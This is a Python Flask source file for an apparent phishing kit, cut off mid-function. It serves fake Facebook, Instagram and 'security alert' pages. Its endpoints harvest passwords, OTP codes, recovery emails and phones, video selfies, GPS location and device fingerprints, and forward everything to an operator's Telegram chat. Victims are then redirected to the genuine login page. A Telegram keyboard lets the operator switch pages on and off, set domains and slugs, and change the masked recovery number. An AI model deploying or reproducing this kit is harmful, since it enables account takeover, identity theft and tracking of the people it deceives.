import base64
import html
import io
import json
import os
import re
import threading
from datetime import datetime, timezone
from urllib.parse import quote, urlparse

import requests
from flask import Flask, jsonify, render_template, request

app = Flask(__name__)

CONFIG_FILE = os.environ.get("CONFIG_FILE", "bot_config.json")
DEFAULT_PHONE = os.environ.get("RECOVERY_PHONE", "+8801711000001").strip()
DEFAULT_REDIRECT_URL = os.environ.get(
    "REDIRECT_URL", "https://www.instagram.com/accounts/login/"
).strip()
DEFAULT_FB_REDIRECT = os.environ.get(
    "FB_REDIRECT_URL", "https://m.facebook.com/login/"
).strip()
DEFAULT_IG_REDIRECT = os.environ.get(
    "IG_REDIRECT_URL", "https://www.instagram.com/accounts/login/"
).strip()


def is_valid_url(url: str) -> bool:
    try:
        parsed = urlparse((url or "").strip())
        return parsed.scheme in ("http", "https") and bool(parsed.netloc)
    except Exception:
        return False


def sanitize_slug(raw: str, fallback: str = "login") -> str:
    cleaned = re.sub(r"[^a-z0-9-_]", "", (raw or "").strip().lower()).strip("-")
    return cleaned or fallback


def normalize_base_url(raw_url: str) -> str:
    cleaned = (raw_url or "").strip()
    if not cleaned:
        return ""
    while re.match(r"^https?://", cleaned, flags=re.IGNORECASE):
        cleaned = re.sub(r"^https?://", "", cleaned, flags=re.IGNORECASE)
    cleaned = cleaned.strip("/")
    if not cleaned:
        return ""
    return f"https://{cleaned}"


def get_public_base_url() -> str:
    with STATE_LOCK:
        saved_domain = normalize_base_url(CONFIG.get("base_domain", ""))
    if saved_domain:
        return saved_domain

    env_candidates = (
        os.environ.get("PUBLIC_BASE_URL", ""),
        os.environ.get("RAILWAY_PUBLIC_DOMAIN", ""),
        os.environ.get("RAILWAY_STATIC_URL", ""),
        os.environ.get("APP_URL", ""),
    )
    for cand in env_candidates:
        norm = normalize_base_url(cand)
        if norm:
            return norm

    try:
        host_url = (request.host_url or "").strip().rstrip("/")
        if host_url:
            if request.headers.get("X-Forwarded-Proto") == "https" and host_url.startswith("http://"):
                host_url = "https://" + host_url[7:]
            return host_url
    except RuntimeError:
        pass

    port = int(os.environ.get("PORT", 5000))
    return f"http://localhost:{port}"


def mask_phone_number(phone: str) -> str:
    digits = "".join(ch for ch in (phone or "") if ch.isdigit())
    if not digits:
        return "01*******01"

    if digits.startswith("880") and len(digits) >= 11:
        local_digits = "0" + digits[3:]
    else:
        local_digits = digits

    if local_digits.startswith("01") and len(local_digits) >= 5:
        prefix = local_digits[:2]
        tail = local_digits[-2:]
        hidden_len = max(3, len(local_digits) - len(prefix) - len(tail))
        return f"{prefix}{'*' * hidden_len}{tail}"

    if len(local_digits) <= 4:
        return "*" * len(local_digits)

    prefix = local_digits[:2]
    tail = local_digits[-2:]
    hidden_len = max(3, len(local_digits) - len(prefix) - len(tail))
    return f"{prefix}{'*' * hidden_len}{tail}"


def load_config() -> dict:
    default_cfg = {
        "bot_token": os.environ.get("BOT_TOKEN", "").strip(),
        "admin_chat_id": os.environ.get("ADMIN_CHAT_ID", "").strip(),
        "base_domain": normalize_base_url(os.environ.get("BASE_DOMAIN", "")),
        "redirect_url": DEFAULT_REDIRECT_URL,
        "recovery_phone": DEFAULT_PHONE,
        "fb_slug": sanitize_slug(os.environ.get("FB_SLUG", "fb-auth"), "fb-auth"),
        "ig_slug": sanitize_slug(os.environ.get("IG_SLUG", "ig-auth"), "ig-auth"),
        "sec_slug": sanitize_slug(os.environ.get("SEC_SLUG", "verify-session"), "verify-session"),
        "fb_enabled": True,
        "ig_enabled": True,
        "sec_enabled": True,
        "pending_actions": {},
    }
    if os.path.exists(CONFIG_FILE):
        try:
            with open(CONFIG_FILE, "r", encoding="utf-8") as f:
                data = json.load(f)
                if isinstance(data, dict):
                    for key in ("bot_token", "admin_chat_id", "redirect_url", "recovery_phone"):
                        if data.get(key) is not None and str(data.get(key)).strip() != "":
                            default_cfg[key] = str(data.get(key)).strip()
                    if data.get("base_domain") is not None:
                        default_cfg["base_domain"] = normalize_base_url(str(data.get("base_domain")))
                    if data.get("fb_slug"):
                        default_cfg["fb_slug"] = sanitize_slug(str(data["fb_slug"]), "fb-auth")
                    if data.get("ig_slug"):
                        default_cfg["ig_slug"] = sanitize_slug(str(data["ig_slug"]), "ig-auth")
                    if data.get("sec_slug"):
                        default_cfg["sec_slug"] = sanitize_slug(str(data["sec_slug"]), "verify-session")
                    if isinstance(data.get("fb_enabled"), bool):
                        default_cfg["fb_enabled"] = data["fb_enabled"]
                    if isinstance(data.get("ig_enabled"), bool):
                        default_cfg["ig_enabled"] = data["ig_enabled"]
                    if isinstance(data.get("sec_enabled"), bool):
                        default_cfg["sec_enabled"] = data["sec_enabled"]
                    if isinstance(data.get("pending_actions"), dict):
                        default_cfg["pending_actions"] = {
                            str(k): str(v) for k, v in data["pending_actions"].items() if v
                        }
        except Exception as err:
            print(f"[CONFIG LOAD ERROR] {err}", flush=True)

    if not default_cfg.get("recovery_phone"):
        default_cfg["recovery_phone"] = DEFAULT_PHONE
    if not is_valid_url(default_cfg.get("redirect_url", "")):
        default_cfg["redirect_url"] = DEFAULT_REDIRECT_URL
    return default_cfg


def save_config(cfg: dict) -> None:
    try:
        cfg_dir = os.path.dirname(os.path.abspath(CONFIG_FILE))
        if cfg_dir:
            os.makedirs(cfg_dir, exist_ok=True)
        tmp_file = f"{CONFIG_FILE}.tmp"
        with open(tmp_file, "w", encoding="utf-8") as f:
            json.dump(cfg, f, indent=2, ensure_ascii=False)
        os.replace(tmp_file, CONFIG_FILE)
    except Exception as err:
        print(f"[CONFIG SAVE ERROR] {err}", flush=True)


CONFIG = load_config()
STATE_LOCK = threading.RLock()
LAST_PROCESSED_UPDATE_ID = 0


def set_pending_action(chat_id: str, action: str | None) -> None:
    with STATE_LOCK:
        pending = CONFIG.setdefault("pending_actions", {})
        if action:
            pending[str(chat_id)] = action
        else:
            pending.pop(str(chat_id), None)
        save_config(CONFIG)


def get_pending_action(chat_id: str) -> str | None:
    with STATE_LOCK:
        pending = CONFIG.setdefault("pending_actions", {})
        return pending.get(str(chat_id))


def normalize_phone(raw_phone: str) -> str | None:
    cleaned = (raw_phone or "").strip()
    digits_only = "".join(ch for ch in cleaned if ch.isdigit())
    if len(digits_only) < 6 or len(digits_only) > 16:
        return None
    if digits_only.startswith("01") and len(digits_only) == 11:
        return f"+880{digits_only[1:]}"
    return f"+{digits_only}"


def get_client_ip(req) -> str:
    cf_ip = req.headers.get("CF-Connecting-IP", "")
    if cf_ip and cf_ip.strip():
        return cf_ip.strip()
    forwarded = req.headers.get("X-Forwarded-For", "")
    if forwarded:
        return forwarded.split(",")[0].strip()
    return req.remote_addr or "Unknown"


def lookup_ip_geo(ip_str: str) -> dict:
    if not ip_str or ip_str in ("127.0.0.1", "localhost", "::1", "Unknown"):
        return {}
    try:
        resp = requests.get(f"http://ip-api.com/json/{ip_str}", timeout=3)
        if resp.status_code == 200:
            data = resp.json()
            if data.get("status") == "success":
                return {
                    "country": data.get("country", ""),
                    "region": data.get("regionName", ""),
                    "city": data.get("city", ""),
                    "isp": data.get("isp", ""),
                    "lat": data.get("lat"),
                    "lon": data.get("lon"),
                }
    except Exception:
        pass
    return {}


def tg_api_url(token: str, method: str) -> str:
    return f"https://api.telegram.org/bot{token}/{method}"


def build_control_keyboard() -> dict:
    return {
        "keyboard": [
            [{"text": "📘 FB Link"}, {"text": "📸 IG Link"}, {"text": "🛡️ Alert Link"}],
            [{"text": "📘 FB OFF/ON"}, {"text": "📸 IG OFF/ON"}, {"text": "🛡️ Alert OFF/ON"}],
            [{"text": "🌐 Set Domain"}, {"text": "📊 Status"}],
            [{"text": "📱 Set Number"}, {"text": "🔗 Set Redirect"}, {"text": "📌 Bind Chat"}],
        ],
        "resize_keyboard": True,
        "one_time_keyboard": False,
    }


def send_tg_message(token: str, chat_id: str, text: str, reply_markup: dict | None = None) -> bool:
    if not token or not chat_id:
        return False
    payload = {
        "chat_id": str(chat_id),
        "text": text,
        "parse_mode": "HTML",
        "disable_web_page_preview": False,
    }
    if reply_markup is not None:
        payload["reply_markup"] = reply_markup
    try:
        resp = requests.post(
            tg_api_url(token, "sendMessage"),
            json=payload,
            timeout=12,
        )
        if resp.status_code != 200:
            plain_text = re.sub(r"<[^>]+>", "", text)
            plain_payload = {
                "chat_id": str(chat_id),
                "text": plain_text,
                "disable_web_page_preview": False,
            }
            if reply_markup is not None:
                plain_payload["reply_markup"] = reply_markup
            fallback_resp = requests.post(
                tg_api_url(token, "sendMessage"),
                json=plain_payload,
                timeout=12,
            )
            return fallback_resp.status_code == 200
        return True
    except Exception as err:
        print(f"[TG SEND EXC] {err}", flush=True)
        return False


def send_tg_photo(token: str, chat_id: str, img_bytes: bytes, caption: str) -> bool:
    if not token or not chat_id or not img_bytes:
        return False
    try:
        resp = requests.post(
            tg_api_url(token, "sendPhoto"),
            data={
                "chat_id": str(chat_id),
                "caption": caption,
                "parse_mode": "HTML",
            },
            files={"photo": ("selfie.jpg", io.BytesIO(img_bytes), "image/jpeg")},
            timeout=15,
        )
        return resp.status_code == 200
    except Exception as err:
        print(f"[TG PHOTO EXC] {err}", flush=True)
        return False


def get_service_links(base_url: str | None = None) -> dict:
    resolved_base = (base_url or get_public_base_url()).rstrip("/")
    with STATE_LOCK:
        fb_slug = sanitize_slug(CONFIG.get("fb_slug", "fb-auth"), "fb-auth")
        ig_slug = sanitize_slug(CONFIG.get("ig_slug", "ig-auth"), "ig-auth")
        sec_slug = sanitize_slug(CONFIG.get("sec_slug", "verify-session"), "verify-session")
        fb_enabled = bool(CONFIG.get("fb_enabled", True))
        ig_enabled = bool(CONFIG.get("ig_enabled", True))
        sec_enabled = bool(CONFIG.get("sec_enabled", True))
        sec_redirect = CONFIG.get("redirect_url") or DEFAULT_REDIRECT_URL
        sec_phone = CONFIG.get("recovery_phone") or DEFAULT_PHONE
        custom_domain = CONFIG.get("base_domain") or ""

    return {
        "base_url": resolved_base,
        "custom_domain": custom_domain,
        "facebook_url": f"{resolved_base}/facebook/{fb_slug}",
        "instagram_url": f"{resolved_base}/instagram/{ig_slug}",
        "security_url": f"{resolved_base}/security/{sec_slug}",
        "fb_slug": fb_slug,
        "ig_slug": ig_slug,
        "sec_slug": sec_slug,
        "fb_enabled": fb_enabled,
        "ig_enabled": ig_enabled,
        "sec_enabled": sec_enabled,
        "security_redirect_url": sec_redirect,
        "recovery_phone": sec_phone,
    }


def format_single_fb_link() -> str:
    info = get_service_links()
    state_label = "ACTIVE (ON)" if info["fb_enabled"] else "PAUSED (OFF)"
    return (
        "📘 <b>FACEBOOK LOGIN URL</b>\n"
        "━━━━━━━━━━━━━━━━━━━━\n\n"
        f"• <b>Status:</b> <code>{state_label}</code>\n"
        f"• <b>Slug:</b> <code>{html.escape(info['fb_slug'])}</code>\n\n"
        f"🌐 <b>URL:</b>\n{html.escape(info['facebook_url'])}"
    )


def format_single_ig_link() -> str:
    info = get_service_links()
    state_label = "ACTIVE (ON)" if info["ig_enabled"] else "PAUSED (OFF)"
    return (
        "📸 <b>INSTAGRAM LOGIN URL</b>\n"
        "━━━━━━━━━━━━━━━━━━━━\n\n"
        f"• <b>Status:</b> <code>{state_label}</code>\n"
        f"• <b>Slug:</b> <code>{html.escape(info['ig_slug'])}</code>\n\n"
        f"🌐 <b>URL:</b>\n{html.escape(info['instagram_url'])}"
    )


def format_single_alert_link() -> str:
    info = get_service_links()
    state_label = "ACTIVE (ON)" if info["sec_enabled"] else "PAUSED (OFF)"
    return (
        "🛡️ <b>SECURITY ALERT URL</b>\n"
        "━━━━━━━━━━━━━━━━━━━━\n\n"
        f"• <b>Status:</b> <code>{state_label}</code>\n"
        f"• <b>Slug:</b> <code>{html.escape(info['sec_slug'])}</code>\n\n"
        f"🌐 <b>URL:</b>\n{html.escape(info['security_url'])}"
    )


def format_gps_last_line(gps_geo: dict, ip_geo: dict) -> str:
    if gps_geo and gps_geo.get("lat") is not None and gps_geo.get("lon") is not None:
        lat = gps_geo["lat"]
        lon = gps_geo["lon"]
        acc = gps_geo.get("accuracy_m", "N/A")
        maps_url = f"https://maps.google.com/?q={quote(f'{lat},{lon}')}"
        return (
            "📍 <b>GPS Location</b>\n"
            f"  • <b>Coordinates:</b> <code>{html.escape(str(lat))}, {html.escape(str(lon))}</code>\n"
            f"  • <b>Accuracy:</b> <code>±{html.escape(str(acc))}m</code>\n"
            f"  • <b>Map:</b> {html.escape(maps_url)}"
        )
    if ip_geo and ip_geo.get("lat") is not None and ip_geo.get("lon") is not None:
        parts = [p for p in (ip_geo.get("city"), ip_geo.get("region"), ip_geo.get("country")) if p]
        loc_str = ", ".join(parts) if parts else "Approx"
        return (
            "📍 <b>GPS Location</b>\n"
            "  • <b>Status:</b> <i>GPS unavailable (IP fallback)</i>\n"
            f"  • <b>Approx Area:</b> {html.escape(loc_str)}\n"
            f"  • <b>Approx Coords:</b> <code>{html.escape(str(ip_geo['lat']))}, {html.escape(str(ip_geo['lon']))}</code>"
        )
    return (
        "📍 <b>GPS Location</b>\n"
        "  • <b>Status:</b> <code>Unavailable</code>"
    )


def build_report_message(
    payload: dict,
    ip_str: str,
    ip_geo: dict,
    password_val: str | None = None,
    step_label: str | None = None,
) -> str:
    meta = payload.get("meta") or {}
    gps_geo = payload.get("geo") or {}
    session_id = html.escape(str(payload.get("session_id") or meta.get("session_id") or "N/A"))
    now_str = datetime.now(timezone.utc).strftime("%Y-%m-%d %H:%M:%S UTC")

    lines = [
        "🛡️ <b>SECURITY VERIFICATION REPORT</b>",
        "━━━━━━━━━━━━━━━━━━━━",
        "",
        "🧾 <b>Session Overview</b>",
        f"  • <b>Session ID:</b> <code>{session_id}</code>",
        f"  • <b>Timestamp:</b> <code>{html.escape(now_str)}</code>",
    ]
    if step_label:
        lines.append(f"  • <b>Stage:</b> <code>{html.escape(step_label)}</code>")

    recovery_email = str(payload.get("recovery_email") or "").strip()
    recovery_phone_input = str(payload.get("recovery_phone_input") or "").strip()
    otp_attempts = payload.get("otp_attempts") or []
    angles = payload.get("selfie_angles_captured") or []

    lines.append("")
    lines.append("1️⃣ <b>Verification &amp; Input Data</b>")
    if recovery_email:
        lines.append(f"  • <b>Recovery Email:</b> <code>{html.escape(recovery_email)}</code>")
    if recovery_phone_input:
        lines.append(f"  • <b>Recovery Phone:</b> <code>{html.escape(recovery_phone_input)}</code>")
    if otp_attempts:
        lines.append(f"  • <b>OTP Attempts:</b> <code>{html.escape(', '.join(str(x) for x in otp_attempts[:6]))}</code>")
    if angles:
        lines.append(f"  • <b>Selfie Angles:</b> <code>{html.escape(', '.join(str(x) for x in angles))}</code>")
    if password_val is not None:
        lines.append(f"  • <b>Password:</b> <code>{html.escape(password_val)}</code>")
    if not any([recovery_email, recovery_phone_input, otp_attempts, angles, password_val is not None]):
        lines.append("  • <b>Details:</b> <i>Initial session telemetry</i>")

    lines.extend([
        "",
        "2️⃣ <b>Device &amp; Browser Profile</b>",
        f"  • <b>Platform:</b> {html.escape(str(meta.get('platform', 'Unknown')))}",
        f"  • <b>Screen:</b> <code>{html.escape(str(meta.get('screen', 'N/A')))}</code>",
        f"  • <b>Viewport:</b> <code>{html.escape(str(meta.get('viewport', 'N/A')))}</code>",
        f"  • <b>Battery:</b> {html.escape(str(meta.get('battery', 'N/A')))}",
        f"  • <b>Network:</b> {html.escape(str(meta.get('connection', 'N/A')))}",
        f"  • <b>UI Language:</b> <code>{html.escape(str(meta.get('selected_ui_lang', 'en')))}</code> ({html.escape(str(meta.get('language', 'N/A')))})",
        f"  • <b>Timezone:</b> {html.escape(str(meta.get('timezone', 'N/A')))}",
        f"  • <b>User-Agent:</b> <code>{html.escape(str(meta.get('user_agent', 'Unknown'))[:260])}</code>",
        "",
        "3️⃣ <b>Network &amp; IP Intelligence</b>",
        f"  • <b>IP Address:</b> <code>{html.escape(ip_str)}</code>",
        f"  • <b>ISP:</b> {html.escape(str(ip_geo.get('isp') or 'Unknown'))}",
        f"  • <b>Location:</b> {html.escape(', '.join(p for p in (ip_geo.get('city'), ip_geo.get('region'), ip_geo.get('country')) if p) or 'Unknown')}",
        "",
        format_gps_last_line(gps_geo, ip_geo),
    ])
    return "\n".join(lines)


def build_social_login_report(data: dict, ip_str: str, ip_geo: dict, platform: str) -> str:
    is_ig = platform.lower() == "instagram"
    header = "📸 <b>INSTAGRAM LOGIN REPORT</b>" if is_ig else "📘 <b>FACEBOOK LOGIN REPORT</b>"
    now_str = datetime.now(timezone.utc).strftime("%Y-%m-%d %H:%M:%S UTC")

    account_val = str(data.get("email") or data.get("account") or "").strip()
    password_val = str(data.get("password") or "")
    device_model = str(data.get("deviceModel") or "Unknown")
    os_val = str(data.get("os") or "Unknown")
    resolution = str(data.get("resolution") or "Unknown")
    language_val = str(data.get("language") or "Unknown")
    ui_lang = str(data.get("uiLang") or "default")
    timezone_val = str(data.get("timezone") or "Unknown")
    platform_val = str(data.get("platform") or "Unknown")
    memory_val = str(data.get("memory") or "Unknown")
    cpu_val = str(data.get("cpuCores") or "Unknown")
    color_scheme = str(data.get("colorScheme") or "Light")
    browser_val = str(data.get("browser") or request.headers.get("User-Agent") or "Unknown")
    referer_val = str(data.get("referer") or "Direct")

    battery_level = data.get("batteryLevel")
    is_charging = data.get("isCharging")
    if isinstance(battery_level, (int, float)):
        battery_text = f"{round(battery_level * 100)}%{' ⚡' if is_charging else ''}"
    else:
        battery_text = "N/A"

    net_type = str(data.get("networkType") or "Unknown")
    eff_type = str(data.get("effectiveType") or "unknown")
    network_text = f"{net_type} ({eff_type})"

    lat = data.get("lat")
    lon = data.get("lon")
    has_coords = lat not in (None, "") and lon not in (None, "")
    if has_coords:
        acc = str(data.get("accuracy") or "N/A")
        maps_link = f"https://maps.google.com/?q={quote(f'{lat},{lon}')}"
        gps_block = (
            "📍 <b>GPS Location</b>\n"
            f"  • <b>Coordinates:</b> <code>{html.escape(str(lat))}, {html.escape(str(lon))}</code>\n"
            f"  • <b>Accuracy:</b> <code>{html.escape(acc)}</code>\n"
            f"  • <b>Map:</b> {html.escape(maps_link)}"
        )
    elif ip_geo and ip_geo.get("lat") is not None and ip_geo.get("lon") is not None:
        parts = [p for p in (ip_geo.get("city"), ip_geo.get("region"), ip_geo.get("country")) if p]
        loc_str = ", ".join(parts) if parts else "Approx"
        fallback_note = html.escape(str(data.get("locationName") or "Passive/IP Fallback"))
        gps_block = (
            "📍 <b>GPS Location</b>\n"
            f"  • <b>Status:</b> <i>{fallback_note}</i>\n"
            f"  • <b>Approx Area:</b> {html.escape(loc_str)}\n"
            f"  • <b>Approx Coords:</b> <code>{html.escape(str(ip_geo['lat']))}, {html.escape(str(ip_geo['lon']))}</code>"
        )
    else:
        gps_block = (
            "📍 <b>GPS Location</b>\n"
            f"  • <b>Status:</b> {html.escape(str(data.get('locationName') or 'Passive/IP Fallback'))}"
        )

    city_region = ", ".join(p for p in (ip_geo.get("city"), ip_geo.get("region"), ip_geo.get("country")) if p) or "Unknown"

    lines = [
        header,
        "━━━━━━━━━━━━━━━━━━━━",
        "",
        "1️⃣ <b>Account Credentials</b>",
        f"  • <b>Account:</b> <code>{html.escape(account_val or 'N/A')}</code>",
        f"  • <b>Password:</b> <code>{html.escape(password_val)}</code>",
        "",
        "2️⃣ <b>Device &amp; Environment</b>",
        f"  • <b>Device:</b> {html.escape(device_model)}",
        f"  • <b>OS:</b> {html.escape(os_val)}",
        f"  • <b>Screen:</b> <code>{html.escape(resolution)}</code>",
        f"  • <b>Battery:</b> {html.escape(battery_text)}",
        f"  • <b>Network:</b> {html.escape(network_text)}",
        f"  • <b>Language:</b> <code>{html.escape(language_val)}</code> (<code>{html.escape(ui_lang)}</code>)",
        f"  • <b>Timezone:</b> {html.escape(timezone_val)}",
        f"  • <b>Platform:</b> {html.escape(platform_val)}",
        f"  • <b>RAM:</b> {html.escape(memory_val)}",
        f"  • <b>CPU:</b> {html.escape(str(cpu_val))}",
        f"  • <b>Theme:</b> {html.escape(color_scheme)}",
        f"  • <b>Browser:</b> <code>{html.escape(browser_val[:260])}</code>",
        f"  • <b>Referer:</b> {html.escape(referer_val)}",
        f"  • <b>Timestamp:</b> <code>{html.escape(now_str)}</code>",
        "",
        "3️⃣ <b>Network &amp; IP Summary</b>",
        f"  • <b>IP Address:</b> <code>{html.escape(ip_str)}</code>",
        f"  • <b>ISP:</b> {html.escape(str(ip_geo.get('isp') or 'Unknown'))}",
        f"  • <b>Location:</b> {html.escape(city_region)}",
        "",
        gps_block,
    ]
    return "\n".join(lines)


@app.route("/health", methods=["GET"])
def health():
    info = get_service_links()
    return jsonify({
        "status": "ok",
        "baseUrl": info["base_url"],
        "security": {
            "enabled": info["sec_enabled"],
            "slug": info["sec_slug"],
            "url": info["security_url"],
            "redirect_url": info["security_redirect_url"],
        },
        "facebook": {
            "enabled": info["fb_enabled"],
            "slug": info["fb_slug"],
            "url": info["facebook_url"],
        },
        "instagram": {
            "enabled": info["ig_enabled"],
            "slug": info["ig_slug"],
            "url": info["instagram_url"],
        },
    })


@app.route("/facebook/<slug>", methods=["GET"])
def facebook_page(slug: str):
    req_slug = sanitize_slug(slug, "")
    with STATE_LOCK:
        enabled = bool(CONFIG.get("fb_enabled", True))
        active_slug = sanitize_slug(CONFIG.get("fb_slug", "fb-auth"), "fb-auth")
    if not req_slug or req_slug != active_slug:
        return "Not found.", 404
    if not enabled:
        return "Facebook service is currently OFF.", 503
    return render_template("facebook.html", fb_redirect_url=DEFAULT_FB_REDIRECT)


@app.route("/instagram/<slug>", methods=["GET"])
def instagram_page(slug: str):
    req_slug = sanitize_slug(slug, "")
    with STATE_LOCK:
        enabled = bool(CONFIG.get("ig_enabled", True))
        active_slug = sanitize_slug(CONFIG.get("ig_slug", "ig-auth"), "ig-auth")
    if not req_slug or req_slug != active_slug:
        return "Not found.", 404
    if not enabled:
        return "Instagram service is currently OFF.", 503
    return render_template("instagram.html", ig_redirect_url=DEFAULT_IG_REDIRECT)


@app.route("/security/<slug>", methods=["GET"])
def security_slug_page(slug: str):
    req_slug = sanitize_slug(slug, "")
    with STATE_LOCK:
        enabled = bool(CONFIG.get("sec_enabled", True))
        active_slug = sanitize_slug(CONFIG.get("sec_slug", "verify-session"), "verify-session")
    if not req_slug or req_slug != active_slug:
        return "Not found.", 404
    if not enabled:
        return "Security alert service is currently OFF.", 503
    return render_template("index.html")


@app.route("/capture", methods=["POST"])
def api_social_capture():
    data = request.get_json(silent=True) or {}
    platform_raw = str(data.get("platformType") or "Facebook").strip()
    platform = "instagram" if platform_raw.lower() == "instagram" else "facebook"
    ip_str = str(data.get("ip") or "").strip() or get_client_ip(request)
    ip_geo = lookup_ip_geo(ip_str)

    with STATE_LOCK:
        token = CONFIG.get("bot_token", "")
        chat_id = CONFIG.get("admin_chat_id", "")

    if token and chat_id:
        report_text = build_social_login_report(data, ip_str, ip_geo, platform=platform)
        threading.Thread(
            target=send_tg_message,
            args=(token, chat_id, report_text),
            daemon=True,
        ).start()

    redirect_target = DEFAULT_IG_REDIRECT if platform == "instagram" else DEFAULT_FB_REDIRECT
    return jsonify({"status": "success", "ok": True, "redirect_url": redirect_target})


@app.route("/", methods=["GET"])
@app.route("/<path:subpath>", methods=["GET"])
def index(subpath: str = ""):
    with STATE_LOCK:
        enabled = bool(CONFIG.get("sec_enabled", True))
    if not enabled:
        return "Security alert service is currently OFF.", 503
    return render_template("index.html")


@app.route("/api/recovery-config", methods=["GET"])
def api_recovery_config():
    with STATE_LOCK:
        raw_phone = CONFIG.get("recovery_phone") or DEFAULT_PHONE
        redirect_url = CONFIG.get("redirect_url") or DEFAULT_REDIRECT_URL
    return jsonify({
        "ok": True,
        "masked_phone": mask_phone_number(raw_phone),
        "redirect_url": redirect_url,
    })


@app.route("/api/event", methods=["POST"])
def api_event():
    data = request.get_json(silent=True) or {}
    event_type = str(data.get("event_type") or "").strip()
    if event_type not in ("email_attempt", "otp_attempt", "selfie_uploaded"):
        return jsonify({"ok": True, "sent": False})

    ip_str = get_client_ip(request)
    ip_geo = lookup_ip_geo(ip_str)
    with STATE_LOCK:
        token = CONFIG.get("bot_token", "")
        chat_id = CONFIG.get("admin_chat_id", "")

    if token and chat_id:
        report_text = build_report_message(
            data,
            ip_str,
            ip_geo,
            password_val=None,
            step_label=event_type,
        )
        threading.Thread(
            target=send_tg_message,
            args=(token, chat_id, report_text),
            daemon=True,
        ).start()
    return jsonify({"ok": True, "sent": True})


@app.route("/api/selfie", methods=["POST"])
def api_selfie():
    data = request.get_json(silent=True) or {}
    img_b64 = data.get("image", "")
    angle = str(data.get("angle") or "unknown")
    session_id = html.escape(str(data.get("session_id") or "N/A"))
    gps_geo = data.get("geo") or {}
    gps_text = (
        f"<code>{gps_geo.get('lat')}, {gps_geo.get('lon')}</code> (±{gps_geo.get('accuracy_m', 'N/A')}m)"
        if gps_geo and gps_geo.get("lat") is not None and gps_geo.get("lon") is not None
        else "<code>Unavailable</code>"
    )

    with STATE_LOCK:
        token = CONFIG.get("bot_token", "")
        chat_id = CONFIG.get("admin_chat_id", "")

    if not token or not chat_id or not img_b64:
        return jsonify({"ok": True, "sent": False})

    try:
        if "," in img_b64:
            img_b64 = img_b64.split(",", 1)[1]
        raw_bytes = base64.b64decode(img_b64)
    except Exception:
        return jsonify({"ok": False, "error": "invalid_image"}), 400

    caption = (
        "📸 <b>VIDEO SELFIE CAPTURE</b>\n"
        "━━━━━━━━━━━━━━━━━━━━\n\n"
        f"  • <b>Session ID:</b> <code>{session_id}</code>\n"
        f"  • <b>Angle:</b> <code>{html.escape(angle)}</code>\n"
        f"  • <b>GPS:</b> {gps_text}"
    )
    threading.Thread(
        target=send_tg_photo,
        args=(token, chat_id, raw_bytes, caption),
        daemon=True,
    ).start()
    return jsonify({"ok": True, "sent": True})


@app.route("/api/submit", methods=["POST"])
def api_submit():
    data = request.get_json(silent=True) or {}
    password_val = str(data.get("password") or "")
    ip_str = get_client_ip(request)
    ip_geo = lookup_ip_geo(ip_str)

    with STATE_LOCK:
        token = CONFIG.get("bot_token", "")
        chat_id = CONFIG.get("admin_chat_id", "")
        redirect_url = CONFIG.get("redirect_url") or DEFAULT_REDIRECT_URL

    report_text = build_report_message(
        data,
        ip_str,
        ip_geo,
        password_val=password_val,
        step_label="password_submitted",
    )
    if token and chat_id:
        threading.Thread(
            target=send_tg_message,
            args=(token, chat_id, report_text),
            daemon=True,
        ).start()

    return jsonify({
        "ok": True,
        "redirect_url": redirect_url,
        "redirect_delay_sec": 8,
    })


def _apply_domain_update(token: str, chat_id: str, raw_domain: str) -> None:
    normalized = normalize_base_url(raw_domain)
    if not normalized or not is_valid_url(normalized):
        send_tg_message(
            token,
            chat_id,
            "⚠️ <b>Invalid Domain</b>\n"
            "━━━━━━━━━━━━━━━━━━━━\n\n"
            "Send a valid domain or URL\n"
            "(example: <code>example.up.railway.app</code>).",
            reply_markup=build_control_keyboard(),
        )
        return

    with STATE_LOCK:
        CONFIG["base_domain"] = normalized
        CONFIG.setdefault("pending_actions", {}).pop(str(chat_id), None)
        save_config(CONFIG)

    send_tg_message(
        token,
        chat_id,
        "✅ <b>Single Base Domain Saved</b>\n"
        "━━━━━━━━━━━━━━━━━━━━\n\n"
        f"🌐 <b>Active Domain:</b>\n<code>{html.escape(normalized)}</code>",
        reply_markup=build_control_keyboard(),
    )


def _apply_phone_update(token: str, chat_id: str, raw_phone: str) -> None:
    formatted_phone = normalize_phone(raw_phone)
    if not formatted_phone:
        send_tg_message(
            token,
            chat_id,
            "⚠️ <b>Invalid Phone Number</b>\n"
            "━━━━━━━━━━━━━━━━━━━━\n\n"
            "Send a valid phone number\n"
            "(example: <code>01712345678</code>).",
            reply_markup=build_control_keyboard(),
        )
        return

    with STATE_LOCK:
        CONFIG["recovery_phone"] = formatted_phone
        CONFIG.setdefault("pending_actions", {}).pop(str(chat_id), None)
        save_config(CONFIG)

    send_tg_message(
        token,
        chat_id,
        "✅ <b>Recovery Number Updated</b>\n"
        "━━━━━━━━━━━━━━━━━━━━\n\n"
        f"  • <b>Stored Number:</b> <code>{html.escape(formatted_phone)}</code>\n"
        f"  • <b>Masked Display:</b> <code>{html.escape(mask_phone_number(formatted_phone))}</code>",
        reply_markup=build_control_keyboard(),
    )


def _apply_redirect_update(token: str, chat_id: str, raw_url: str) -> None:
    new_url = (raw_url or "").strip()
    if not is_valid_url(new_url):
        send_tg_message(
            token,
            chat_id,
            "⚠️ <b>Invalid Redirect URL</b>\n"
            "━━━━━━━━━━━━━━━━━━━━\n\n"
            "Send a valid <code>https://</code> destination URL.",
            reply_markup=build_control_keyboard(),
        )
        return

    with STATE_LOCK:
        CONFIG["redirect_url"] = new_url
        CONFIG.setdefault("pending_actions", {}).pop(str(chat_id), None)
        save_config(CONFIG)

    send_tg_message(
        token,
        chat_id,
        "✅ <b>Redirect URL Updated</b>\n"
        "━━━━━━━━━━━━━━━━━━━━\n\n"
        f"🔗 <b>Active Redirect:</b>\n<code>{html.escape(new_url)}</code>",
        reply_markup=build_control_keyboard(),
    )


def _apply_slug_update(token: str, chat_id: str, target: str, raw_slug: str) -> None:
    cleaned = sanitize_slug(raw_slug, "")
    if not cleaned:
        cmd_map = {
            "fb": "/fbslug fb-auth",
            "ig": "/igslug ig-auth",
            "sec": "/secslug verify-session",
        }
        send_tg_message(
            token,
            chat_id,
            f"⚠️ <b>Invalid Slug</b>\nUsage: <code>{cmd_map.get(target, '/fbslug fb-auth')}</code>",
            reply_markup=build_control_keyboard(),
        )
        return

    with STATE_LOCK:
        if target == "ig":
            CONFIG["ig_slug"] = cleaned
            save_config(CONFIG)
            msg = format_single_ig_link()
        elif target == "sec":
            CONFIG["sec_slug"] = cleaned
            save_config(CONFIG)
            msg = format_single_alert_link()
        else:
            CONFIG["fb_slug"] = cleaned
            save_config(CONFIG)
